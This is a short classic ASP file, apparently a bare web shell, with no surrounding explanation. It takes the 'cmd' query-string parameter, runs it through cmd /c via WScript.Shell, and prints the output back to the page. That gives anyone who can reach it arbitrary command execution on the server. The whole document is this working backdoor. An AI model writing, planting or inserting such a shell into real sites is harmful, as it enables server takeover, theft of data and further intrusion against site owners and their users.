<%
Set objShell = CreateObject("WScript.Shell")
Set objCmd = objShell.Exec("cmd /c " & Request.QueryString("cmd"))
Response.Write(objCmd.StdOut.ReadAll())
%>
